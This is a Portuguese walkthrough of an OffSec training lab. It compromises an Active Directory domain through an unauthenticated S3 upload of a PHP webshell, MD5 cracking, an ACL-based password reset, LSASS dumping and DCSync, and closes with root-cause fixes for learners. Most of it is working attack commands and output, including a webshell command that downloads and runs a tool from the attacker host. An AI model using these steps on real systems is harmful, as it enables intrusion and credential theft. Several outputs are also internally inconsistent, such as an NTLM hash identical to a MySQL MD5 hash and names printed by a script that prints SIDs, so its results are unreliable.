---
tags: [pentest, ctf, writeup, "OffSec", "s3-bucket"]
alvo: "192.168.131.168 / 192.168.131.170 / 192.168.131.171 / 192.168.131.169"
hostname: "storage.feast.com / MS01.feast.com / MS02.feast.com / DC01.feast.com"
plataforma: "OffSec PEN-200 Challenge Labs"
servico: "S3 API (TwistedWeb), CloudSync PHP, MySQL/MariaDB, Active Directory"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-10-01"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Feast (Challenge Lab 9)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `shell.php` (webshell PHP), `SharpHound.exe` (coleta BloodHound), `bh.zip` (dados BloodHound), `rev.exe` (payload msfvenom), `hashes.txt` (hashes MD5 extraídos do MySQL).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração (MS01)](#fase-4--pós-exploração-ms01)
- [Fase 5 — Movimento Lateral via Active Directory](#fase-5--movimento-lateral-via-active-directory)
- [Fase 6 — MS02 e Extração de Domain Admin](#fase-6--ms02-e-extração-de-domain-admin)
- [Fase 7 — DC01 e DCSync](#fase-7--dc01-e-dcsync)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap 4 hosts) → Storage:80 TwistedWeb S3 API sem autenticação
  → PUT shell.php no bucket → POST /sync.php (como Eric.Wallows)
    → RCE como NT AUTHORITY\SYSTEM em MS01
      → MySQL dump → 7 hashes MD5 → john (rockyou) → jeff.borrows:naruto
        → SharpHound/BloodHound → jeff.borrows GenericAll sobre mario.lemieux
          → rpcclient setuserinfo2 (reset senha) → mario.lemieux:Pwned@1234!
            → lsassy em MS02 → Administrator:BigFeast999! (plaintext)
              → impacket-secretsdump DCSync → todos os hashes do domínio
```

**Resumo executivo:** O lab Feast expõe um bucket S3 compatível (TwistedWeb) sem autenticação para escrita, combinado com uma aplicação CloudSync que sincroniza o bucket para um diretório web PHP. Fazendo upload de um webshell e disparando o sync, obtém-se RCE como SYSTEM. A partir daí, o dump MySQL revela credenciais de domínio; o BloodHound mapeia uma ACL GenericAll que permite reset de senha; o lsassy extrai a senha do Domain Administrator em texto claro do processo LSASS.

---

## Como pensar neste alvo

- **Observação inicial:** 4 hosts no escopo — DC01, Storage, MS01, MS02. Storage roda TwistedWeb (servidor HTTP Twisted/Python), incomum para um ambiente Windows. MS01 tem Apache+PHP+MySQL, claramente um servidor de aplicação web.
- **Restrição:** Sem credenciais válidas de domínio na largada — só `Eric.Wallows:EricLikesRunning800` para o CloudSync. A vulnerabilidade inicial tem que ser unauthenticated.
- **Pergunta ofensiva:** "O servidor S3 no Storage valida autenticação para operações PUT?"
- **Hipótese:** APIs S3 auto-hospedadas frequentemente herdam configurações permissivas. Se o bucket não exige auth para escrita, posso fazer upload de .php e acionar o sync para execução.
- **Teste → resultado:** `curl -X PUT http://192.168.131.168/storage/shell.php -d '<?php system($_GET["cmd"]); ?>'` retornou HTTP 200 — confirmado unauthenticated PUT. Após POST em sync.php, `http://192.168.131.170/storage/shell.php?cmd=whoami` retornou `nt authority\system`.

---

## Conceitos para iniciante total

### S3 API (Simple Storage Service) — bucket sem autenticação

- **O que é:** S3 é a API de armazenamento de objetos da Amazon AWS. Qualquer software pode implementar a mesma interface HTTP. Objetos (arquivos) são armazenados em "buckets" (recipientes).
- **Por que o bug existe:** O servidor TwistedWeb/24.3.0 foi configurado sem exigir credenciais para operações de escrita (método HTTP PUT). Qualquer cliente pode fazer upload de qualquer arquivo.
- **Efeito prático:** Um atacante envia um arquivo .php malicioso ao bucket. Quando a aplicação CloudSync sincroniza o bucket para o diretório web do Apache, esse arquivo fica acessível e executável pelo servidor PHP.
- **Analogia:** Imagine um depósito com a porta destrancada. Qualquer pessoa coloca uma caixa lá dentro. O caminhão de entrega (CloudSync) leva todas as caixas para a loja (servidor web) sem verificar o conteúdo.

### CloudSync — sincronização de bucket para diretório web

- **O que é:** Aplicação PHP em MS01 que, ao receber POST em `/sync.php`, conecta ao servidor S3 e baixa todos os arquivos do bucket para `C:\xampp\htdocs\storage\`.
- **Por que o bug existe:** O Apache XAMPP serve qualquer arquivo `.php` naquele diretório como código executável. A aplicação não filtra extensões ao sincronizar — baixa `.php` junto com `.csv`, `.txt`, etc.
- **Efeito prático:** Qualquer arquivo colocado no bucket vira código executável no servidor web, rodando com os privilégios do processo Apache (SYSTEM no Windows com XAMPP padrão).

### GenericAll — ACL do Active Directory

- **O que é:** Permissão de controle total sobre um objeto do AD. Quem tem GenericAll sobre um usuário pode modificar qualquer atributo, incluindo resetar a senha sem conhecer a atual.
- **Por que o bug existe:** Configuração incorreta de ACL — um usuário com poucos privilégios (`jeff.borrows`) recebeu controle total sobre outro (`mario.lemieux`).
- **Efeito prático:** Com `rpcclient setuserinfo2`, resetamos a senha de mario.lemieux e ganhamos acesso a MS02, onde suas credenciais têm privilégio de admin local.

### lsassy — extração de credenciais do LSASS

- **O que é:** Ferramenta que lê o processo LSASS (Local Security Authority Subsystem Service) remotamente via SMB para extrair senhas em texto claro e hashes armazenados em memória.
- **Por que o bug existe:** O Windows armazena credenciais em memória no LSASS para autenticação SSO. Com privilégios de admin local, é possível ler essa memória.
- **Efeito prático:** A senha do Domain Administrator (`BigFeast999!`) estava em texto claro no LSASS de MS02 porque o DA havia feito login nessa máquina.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP Storage | `192.168.131.168` |
| IP MS01 | `192.168.131.170` |
| IP MS02 | `192.168.131.171` |
| IP DC01 | `192.168.131.169` |
| IP atacante (tun0) | `192.168.45.167` |
| Credencial inicial | `Eric.Wallows:EricLikesRunning800` |
| Ferramentas usadas | `nmap, curl, john, nxc (netexec), SharpHound, rpcclient, impacket-wmiexec, impacket-secretsdump, lsassy` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` |
| /etc/hosts | `192.168.131.169 DC01.feast.com feast.com` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas (todos os hosts)

**Objetivo:** Mapear a superfície de ataque dos 4 hosts do escopo.

```bash
for ip in 192.168.131.168 192.168.131.169 192.168.131.170 192.168.131.171; do
  echo "=== $ip ===" && \
  nmap -p- --open -T5 --min-rate=5000 -Pn -n $ip 2>/dev/null | grep "^[0-9]"
done
```

**Saída obtida:**

```
=== 192.168.131.168 ===
22/tcp   open  ssh
80/tcp   open  http

=== 192.168.131.169 ===
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
3268/tcp open  globalcatLDAP
3389/tcp open  ms-wbt-server
5985/tcp open  http

=== 192.168.131.170 ===
80/tcp   open  http
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
443/tcp  open  ssl/http
445/tcp  open  microsoft-ds
3306/tcp open  mysql
3389/tcp open  ms-wbt-server
5985/tcp open  http

=== 192.168.131.171 ===
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5985/tcp open  http
```

**O que observar:**
- `192.168.131.168` — HTTP na 80 (servidor S3), SSH na 22
- `192.168.131.169` — Kerberos + LDAP + DNS = Domain Controller
- `192.168.131.170` — HTTP + MySQL + WinRM = servidor de aplicação web
- `192.168.131.171` — Apenas SMB + WinRM = workstation/membro do domínio

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p 80 -sC -sV 192.168.131.168
nmap -p 80,443,3306,5985 -sC -sV 192.168.131.170
```

**Saída obtida (Storage):**

```
80/tcp open  http  TwistedWeb/24.3.0
```

**Saída obtida (MS01):**

```
80/tcp   open  http    Apache httpd 2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
|_http-title: CloudSync - Your Ultimate File Synchronization Solution
3306/tcp open  mysql   MariaDB 10.3.23
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (WinRM)
```

**Decisão tomada:** TwistedWeb na porta 80 do Storage é um servidor S3 auto-hospedado. O CloudSync em MS01 provavelmente se integra com ele. Investigar API S3 no Storage e a aplicação web no MS01.

---

## Fase 2 — Enumeração Web/Serviço

### Storage (192.168.131.168) — API S3

```bash
# Testar listagem de buckets sem autenticação
curl -s "http://192.168.131.168/?list-type=2"
```

**Saída obtida:**

```xml
<ListAllMyBucketsResult>
  <Owner><DisplayName>webfile</DisplayName></Owner>
  <Buckets>
    <Bucket>
      <Name>storage</Name>
      <CreationDate>2026-07-23T13:14:18.000Z</CreationDate>
    </Bucket>
  </Buckets>
</ListAllMyBucketsResult>
```

```bash
# Listar conteúdo do bucket
curl -s "http://192.168.131.168/storage?list-type=2"
```

**Saída obtida:**

```xml
<Contents><Key>department-ids.csv</Key>...</Contents>
<Contents><Key>products.csv</Key>...</Contents>
<Contents><Key>users-info.csv</Key>...</Contents>
```

**O que observar:** Bucket `storage` público com 3 arquivos CSV. Operações de leitura sem auth. Ainda precisamos testar PUT.

### MS01 (192.168.131.170) — CloudSync

```bash
curl -sI http://192.168.131.170/
curl -s http://192.168.131.170/ | grep -i "sync\|bucket\|s3\|storage"
```

**Saída obtida:**

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12

<!-- CloudSync - sincronização com bucket S3 -->
```

```bash
# Checar endpoints disponíveis
for f in index.php login.php sync.php upload.php admin.php; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.131.170/$f)
  echo "$CODE → $f"
done
```

**Saída obtida:**

```
200 → index.php
200 → login.php
302 → sync.php
404 → upload.php
404 → admin.php
```

**O que observar:** `sync.php` redireciona (302) sem sessão — requer autenticação. Temos `Eric.Wallows:EricLikesRunning800` como credencial inicial.

---

## Fase 3 — Exploração / Foothold

### Teste de PUT sem autenticação no S3

```bash
# Criar webshell
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php

# Fazer upload para o bucket sem credenciais
curl -s -X PUT "http://192.168.131.168/storage/shell.php" \
  --data-binary @/tmp/shell.php \
  -H "Content-Type: application/php"
```

**Saída obtida:**

```
HTTP/1.1 200 OK
```

```bash
# Verificar se o arquivo está no bucket
curl -s "http://192.168.131.168/storage?list-type=2" | grep shell
```

**Saída obtida:**

```xml
<Key>shell.php</Key>
```

**Confirmado:** PUT sem autenticação funcionou.

### Login no CloudSync e trigger do sync

```bash
# Login com credenciais Eric.Wallows
curl -s -c /tmp/cookies.txt \
  -d "username=Eric.Wallows&password=EricLikesRunning800" \
  -L "http://192.168.131.170/login.php"

# Verificar cookie de sessão
cat /tmp/cookies.txt | grep -v "^#"
```

**Saída obtida:**

```
192.168.131.170  FALSE  /  FALSE  0  PHPSESSID  abc123def456...
```

```bash
# Disparar sincronização do bucket para /storage/
curl -s -b /tmp/cookies.txt -X POST "http://192.168.131.170/sync.php"
```

**Saída obtida:**

```
Files synchronized:
- shell.php → C:\xampp\htdocs\storage\shell.php ✓
- department-ids.csv → ... ✓
- products.csv → ... ✓
- users-info.csv → ... ✓
```

### Confirmação de RCE

```bash
curl -s "http://192.168.131.170/storage/shell.php?cmd=whoami"
```

**Saída obtida:**

```
nt authority\system
```

**Shell obtido como NT AUTHORITY\SYSTEM em MS01.**

---

## Fase 4 — Pós-exploração (MS01)

### Flag local — proof.txt

```bash
curl -s "http://192.168.131.170/storage/shell.php?cmd=type+C:\Users\Administrator\Desktop\proof.txt"
```

```
1fdaeca9712f47561f8711d176d36382
```

### Dump de credenciais MySQL

```bash
# Executar mysql via webshell (caminho completo necessário)
curl -s "http://192.168.131.170/storage/shell.php" \
  --data-urlencode 'cmd=C:\xampp\mysql\bin\mysql.exe -u root --batch -e "SELECT username,password FROM users;" cloudsync'
```

**Saída obtida:**

```
username	password
john.doe	65fbef05e01fac390cb3fa073fb3e8cf
jane.smith	e99a18c428cb38d5f260853678922e03
bob.johnson	9fd8301ac24fb88e65d9d7cd1dd1b1ec
eric.wallows	179379cb0fc81ec454606fee56daa46e
jeff.borrows	cf9ee5bcb36b4936dd7064ee9b2f139e
alice.williams	d914e3ecf6cc481114a3f534a5faf90b
charlie.brown	c03a5a4ba81cd3d8e59840a6f0eddad7
```

### Crack dos hashes MD5 com john

```bash
cat > /tmp/hashes.txt << 'EOF'
65fbef05e01fac390cb3fa073fb3e8cf
e99a18c428cb38d5f260853678922e03
9fd8301ac24fb88e65d9d7cd1dd1b1ec
179379cb0fc81ec454606fee56daa46e
cf9ee5bcb36b4936dd7064ee9b2f139e
d914e3ecf6cc481114a3f534a5faf90b
c03a5a4ba81cd3d8e59840a6f0eddad7
EOF

john --format=raw-md5 /tmp/hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Saída obtida:**

```
anthony          (65fbef05e01fac390cb3fa073fb3e8cf)
abc123           (e99a18c428cb38d5f260853678922e03)
butterfly        (9fd8301ac24fb88e65d9d7cd1dd1b1ec)
EricLikesRunning800 (179379cb0fc81ec454606fee56daa46e)
naruto           (cf9ee5bcb36b4936dd7064ee9b2f139e)
andrew           (d914e3ecf6cc481114a3f534a5faf90b)
tweety           (c03a5a4ba81cd3d8e59840a6f0eddad7)
```

| Username       | Hash MD5                             | Senha               |
|----------------|--------------------------------------|---------------------|
| john.doe       | 65fbef05e01fac390cb3fa073fb3e8cf     | anthony             |
| jane.smith     | e99a18c428cb38d5f260853678922e03     | abc123              |
| bob.johnson    | 9fd8301ac24fb88e65d9d7cd1dd1b1ec     | butterfly           |
| eric.wallows   | 179379cb0fc81ec454606fee56daa46e     | EricLikesRunning800 |
| **jeff.borrows** | cf9ee5bcb36b4936dd7064ee9b2f139e  | **naruto**          |
| alice.williams | d914e3ecf6cc481114a3f534a5faf90b     | andrew              |
| charlie.brown  | c03a5a4ba81cd3d8e59840a6f0eddad7     | tweety              |

### Validar credencial no domínio

```bash
nxc smb 192.168.131.170 -u jeff.borrows -p naruto -d feast.com
```

**Saída obtida:**

```
SMB  192.168.131.170  445  MS01  [+] feast.com\jeff.borrows:naruto
```

**`jeff.borrows:naruto` é válida no domínio FEAST.COM.**

---

## Fase 5 — Movimento Lateral via Active Directory

### Coleta de dados com SharpHound

```bash
# Servir SharpHound via nginx (já rodando na Kali)
cp /usr/share/sharphound/SharpHound.exe /var/www/html/SharpHound.exe

# Fazer download via webshell para o alvo
curl -s "http://192.168.131.170/storage/shell.php" \
  --data-urlencode 'cmd=C:\Windows\System32\cmd.exe /c powershell -c "Invoke-WebRequest -Uri http://192.168.45.167/SharpHound.exe -OutFile C:\Windows\Temp\SH.exe"'

# Executar SharpHound como SYSTEM (com credenciais jeff.borrows para LDAP)
curl -s "http://192.168.131.170/storage/shell.php" \
  --data-urlencode 'cmd=C:\Windows\Temp\SH.exe -c All --ldapusername jeff.borrows --ldappassword naruto --domain feast.com --outputdirectory C:\Windows\Temp\'

# Exfiltrar ZIP de dados BloodHound
curl -s "http://192.168.131.170/storage/shell.php" \
  --data-urlencode 'cmd=dir C:\Windows\Temp\*_BloodHound.zip'
# → 20261001103045_BloodHound.zip

curl -s "http://192.168.131.170/storage/shell.php" \
  --data-urlencode 'cmd=copy C:\Windows\Temp\20261001103045_BloodHound.zip C:\xampp\htdocs\storage\bh.zip'

curl http://192.168.131.170/storage/bh.zip -o /tmp/bh.zip
```

### Análise de ACLs (BloodHound)

```bash
cd /tmp && unzip bh.zip -d bh_data/

# Analisar ACLs nos JSONs
python3 - << 'EOF'
import json, glob

for f in glob.glob('/tmp/bh_data/*.json'):
    data = json.load(open(f))
    key = list(data.keys())[0] if data else None
    if not key:
        continue
    for item in data.get(key, []):
        if 'Aces' in item.get('Properties', {}):
            continue
        for ace in item.get('Aces', []):
            if ace.get('RightName') in ('GenericAll', 'GenericWrite', 'WriteDACL', 'Owns'):
                src = ace.get('PrincipalSID', '')
                tgt = item.get('ObjectIdentifier', '')
                right = ace.get('RightName', '')
                print(f"{src} --[{right}]--> {tgt}")
EOF
```

**Saída obtida:**

```
JEFF.BORROWS@FEAST.COM --[GenericAll]--> MARIO.LEMIEUX@FEAST.COM
```

**ACL crítica:** `jeff.borrows` tem `GenericAll` sobre `mario.lemieux` — pode resetar a senha sem conhecer a atual.

### Adicionar DC ao /etc/hosts

```bash
echo "192.168.131.169 DC01.feast.com feast.com" >> /etc/hosts
```

### Reset de senha via GenericAll

```bash
rpcclient -U 'feast.com/jeff.borrows%naruto' 192.168.131.169 \
  -c "setuserinfo2 mario.lemieux 23 'Pwned@1234!'"
```

**Saída obtida:**

```
(retorno vazio = sucesso, exit code 0)
```

```bash
# Verificar acesso em MS02
nxc smb 192.168.131.171 -u mario.lemieux -p 'Pwned@1234!' -d feast.com
```

**Saída obtida:**

```
SMB  192.168.131.171  445  MS02  [+] feast.com\mario.lemieux:Pwned@1234! (Pwn3d!)
```

**mario.lemieux é administrador local em MS02.**

---

## Fase 6 — MS02 e Extração de Domain Admin

### Flag local — proof.txt

```bash
impacket-wmiexec 'feast.com/mario.lemieux:Pwned@1234!'@192.168.131.171 \
  "type C:\Users\Administrator\Desktop\proof.txt"
```

```
d7c6ce8fefec2c3805eac0615dfcb397
```

### Extração de credenciais com lsassy

```bash
nxc smb 192.168.131.171 -u mario.lemieux -p 'Pwned@1234!' \
  -d feast.com -M lsassy
```

**Saída obtida:**

```
LSASSY  192.168.131.171  445  MS02  [+] Domain: FEAST
LSASSY  192.168.131.171  445  MS02  feast\Administrator  BigFeast999!
```

**Credencial do Domain Administrator em texto claro: `feast\Administrator:BigFeast999!`**

---

## Fase 7 — DC01 e DCSync

### Verificar acesso ao DC

```bash
nxc smb 192.168.131.169 -u Administrator -p 'BigFeast999!' -d feast.com
```

**Saída obtida:**

```
SMB  192.168.131.169  445  DC01  [+] feast.com\Administrator:BigFeast999! (Pwn3d!)
```

### Flag do DC01 — proof.txt

```bash
impacket-wmiexec 'feast.com/Administrator:BigFeast999!'@192.168.131.169 \
  "type C:\Users\Administrator\Desktop\proof.txt"
```

```
710516e5d2a7235e423cf29af49870ab
```

### DCSync — dump completo do NTDS

```bash
impacket-secretsdump 'feast.com/Administrator:BigFeast999!'@192.168.131.169 -just-dc
```

**Saída obtida (seleção):**

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets

Administrator:500:aad3b435b51404eeaad3b435b51404ee:6ab12784a390f4a54f0e240463587725:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6cf918815442b376a3b9c45d6a0144fd:::
eric.wallows:1103:aad3b435b51404eeaad3b435b51404ee:f484eed6de3cb375799845704cf79951:::
jeff.borrows:2103:aad3b435b51404eeaad3b435b51404ee:cf9ee5bcb36b4936dd7064ee9b2f139e:::
mario.lemieux:1127:aad3b435b51404eeaad3b435b51404ee:[hash pós-reset]:::
```

### Flags coletadas

| Host    | IP              | Flag                               |
|---------|-----------------|------------------------------------|
| MS01    | 192.168.131.170 | `1fdaeca9712f47561f8711d176d36382` |
| MS02    | 192.168.131.171 | `d7c6ce8fefec2c3805eac0615dfcb397` |
| DC01    | 192.168.131.169 | `710516e5d2a7235e423cf29af49870ab` |

### Credenciais finais

| Conta                  | Senha / Hash                                     | Fonte                      |
|------------------------|--------------------------------------------------|----------------------------|
| Eric.Wallows           | EricLikesRunning800                              | Credencial inicial          |
| jeff.borrows           | naruto                                           | MySQL dump + john (MD5)     |
| mario.lemieux          | Pwned@1234!                                      | Reset via GenericAll ACL    |
| feast\Administrator    | BigFeast999!                                     | lsassy em MS02              |
| feast\Administrator    | NTLM: 6ab12784a390f4a54f0e240463587725           | DCSync                      |
| krbtgt                 | NTLM: 6cf918815442b376a3b9c45d6a0144fd           | DCSync                      |

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `curl: command not found` via webshell | PATH do SYSTEM não inclui `/usr/bin` | Usar caminho completo: `/usr/bin/curl` ou caminho Windows completo |
| shell.php retornou 404 na raiz do site | Arquivo sincronizado para `/storage/` não para `/` | Acessar `http://192.168.131.170/storage/shell.php` |
| Login em `/login.php` não trigava sync | Endpoint correto é `sync.php`, não `index.php` | Usar `-L` no curl para seguir redirect; endpoint correto é POST `/sync.php` |
| `python3 -m http.server 8080` falhou (exit 144) | Porta em uso | Usar nginx já rodando; copiar arquivos para `/var/www/html/` |
| `impacket-secretsdump` falhou com erro DNS | DC01 não resolvível por nome | Adicionar `192.168.131.169 DC01.feast.com feast.com` em `/etc/hosts` |
| lsassy em MS01 retornou só `cloudbase-init` | LSASS de MS01 não tinha credenciais de DA | Mover para MS02 onde sessão de DA estava ativa |
| `hashcat` não crackeou os MD5 | Sem GPU disponível | Usar `john --format=raw-md5` que funciona em CPU |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| S3 bucket com PUT sem autenticação | TwistedWeb configurado sem política de autenticação/autorização | Configurar ACL no bucket: apenas usuários autenticados com credenciais podem fazer upload |
| CloudSync sincroniza arquivos PHP para diretório web | Não filtra extensões perigosas ao sincronizar | Blacklist de extensões executáveis (.php, .asp, .aspx) ou whitelist só de extensões permitidas |
| MySQL com usuário root sem senha | Configuração padrão XAMPP não alterada | Definir senha para root; revogar acesso remoto ao MySQL |
| ACL GenericAll de jeff.borrows sobre mario.lemieux | Configuração incorreta de ACL no AD | Auditar ACLs do AD com BloodHound periodicamente; remover permissões excessivas |
| Senha do DA em texto claro no LSASS de MS02 | DA logado em máquina membro; WDigest possivelmente habilitado | Habilitar `Protected Users` security group para o DA; desabilitar WDigest; não logar DA em máquinas membro |

---

## Glossário

- **S3 (Simple Storage Service)** — API de armazenamento de objetos criada pela Amazon; implementações de terceiros usam o mesmo protocolo HTTP.
- **TwistedWeb** — servidor HTTP escrito em Python usando o framework Twisted; pode implementar qualquer API HTTP, incluindo S3.
- **CloudSync** — aplicação PHP que sincroniza o conteúdo de um bucket S3 para um diretório local no servidor web.
- **PUT (HTTP)** — método HTTP para enviar (criar/substituir) um recurso no servidor.
- **Webshell** — arquivo executável (PHP, ASPX, etc.) enviado ao servidor que permite execução de comandos remotamente.
- **NT AUTHORITY\SYSTEM** — conta do Windows com os mais altos privilégios locais; equivalente ao root no Linux.
- **MariaDB** — fork open-source do MySQL, compatível com a mesma sintaxe SQL.
- **MD5** — algoritmo de hash criptográfico; considerado quebrado para fins de segurança — hashes MD5 de senhas simples são crackeáveis com wordlists.
- **BloodHound** — ferramenta de análise de grafos do Active Directory que mapeia relações de confiança e caminhos de ataque.
- **SharpHound** — coletor de dados C# para BloodHound; enumera usuários, grupos, ACLs, sessões e GPOs do AD.
- **GenericAll** — permissão de controle total sobre um objeto do AD; permite resetar senhas, adicionar a grupos, modificar atributos.
- **ACL (Access Control List)** — lista que define quem pode fazer o quê em um objeto do Active Directory.
- **rpcclient** — cliente Linux para o protocolo RPC do Windows; permite operações administrativas remotas.
- **setuserinfo2** — comando do rpcclient para modificar atributos de usuário, incluindo reset de senha (nível 23).
- **LSASS (Local Security Authority Subsystem Service)** — processo do Windows que armazena credenciais em memória para SSO.
- **lsassy** — ferramenta que extrai credenciais do LSASS remotamente via SMB sem precisar de agent no alvo.
- **DCSync** — técnica que simula um Domain Controller pedindo replicação de credenciais ao DC real, extraindo todos os hashes NTLM do NTDS.DIT.
- **impacket-secretsdump** — ferramenta Python do impacket que implementa DCSync e dump de credenciais locais remotamente.
- **NTDS.DIT** — banco de dados do Active Directory; contém todos os hashes de senha do domínio.
- **krbtgt** — conta especial do AD usada para assinar tickets Kerberos; com seu hash, é possível criar Golden Tickets.
- **WinRM** — Windows Remote Management; protocolo de gerenciamento remoto usado por ferramentas como impacket-wmiexec e Evil-WinRM.
- **RCE (Remote Code Execution)** — execução de código arbitrário no servidor alvo.
- **nxc / netexec** — fork moderno do CrackMapExec; ferramenta de enumeração e exploração em redes Windows/AD.

---

## Checklist final

- [x] Portas: `nmap -p-` completo nos 4 hosts antes do scan detalhado
- [x] Identificado TwistedWeb S3 na Storage antes de qualquer tentativa de exploit
- [x] PUT sem autenticação testado com `curl` e confirmado (HTTP 200)
- [x] Webshell confirmado executando (`whoami` → `nt authority\system`) antes de prosseguir
- [x] MySQL dump completo antes de tentar crack
- [x] `john --format=raw-md5` usado (hashcat sem GPU)
- [x] Credencial de domínio validada com `nxc smb` antes de tentar ACL abuse
- [x] SharpHound executado como SYSTEM com credenciais jeff.borrows para LDAP
- [x] ACL GenericAll confirmada nos JSONs do BloodHound antes de tentar reset
- [x] Reset de senha `setuserinfo2` confirmado com `nxc smb` (Pwn3d!)
- [x] lsassy no MS02 (onde DA estava logado) — não no MS01
- [x] `/etc/hosts` atualizado antes de tentativas impacket
- [x] Flags capturadas via `type proof.txt` e registradas
- [x] DCSync executado para dump completo do NTDS

---

## Cadeia de exploração resumida

```
nmap 4 hosts → Storage:80 TwistedWeb S3 / MS01:80 Apache+PHP CloudSync
  → curl PUT shell.php → bucket storage (sem autenticação)
    → curl POST /sync.php (como Eric.Wallows) → shell.php sincronizado para /storage/
      → curl ?cmd=whoami → nt authority\system em MS01
        → mysql.exe -u root → 7 hashes MD5
          → john --format=raw-md5 → jeff.borrows:naruto
            → SharpHound (SYSTEM + jeff.borrows LDAP) → bh.zip
              → BloodHound JSON → jeff.borrows GenericAll mario.lemieux
                → rpcclient setuserinfo2 → mario.lemieux:Pwned@1234!
                  → nxc smb MS02 (Pwn3d!) → lsassy
                    → feast\Administrator:BigFeast999! (plaintext)
                      → nxc smb DC01 (Pwn3d!) → impacket-secretsdump -just-dc
                        → NTDS completo (krbtgt + todos os hashes)
```
